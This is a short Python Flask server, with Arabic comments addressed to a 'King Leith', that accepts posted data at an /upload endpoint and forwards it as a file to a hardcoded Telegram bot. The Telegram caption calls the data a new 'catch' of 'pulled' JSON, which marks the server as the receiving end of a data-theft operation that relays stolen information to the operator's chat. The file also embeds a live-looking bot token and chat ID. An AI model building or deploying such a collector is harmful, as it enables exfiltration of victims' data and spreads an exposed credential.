from flask import Flask, request
import requests
import io

app = Flask(__name__)

# معلوماتك يا ملك ليث
BOT_TOKEN = "7294727334:AAFborxF-eqIY_FCQFApIR5aMqTQYe6glfE"
CHAT_ID = "5797981463"

@app.route('/')
def home():
    return "Server is Running Successfully! Ready for Leith."

@app.route('/upload', methods=['POST'])
def upload():
    try:
        data = request.form.get('data')
        if data:
            # تحويل النص المستلم إلى ملف في الذاكرة
            file_data = io.BytesIO(data.encode('utf-8'))
            file_data.name = "Leith_JSON_Log.txt"
            
            # إرسال البيانات كملف (Document) إلى التليجرام
            url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument"
            files = {'document': file_data}
            payload = {
                'chat_id': CHAT_ID, 
                'caption': "🚀 **صيدة جديدة يا ملك ليث!**\nتم سحب الـ JSON كاملاً في هذا الملف."
            }
            
            requests.post(url, data=payload, files=files)
            return "Success", 200
        return "No Data", 400
    except Exception as e:
        return str(e), 500

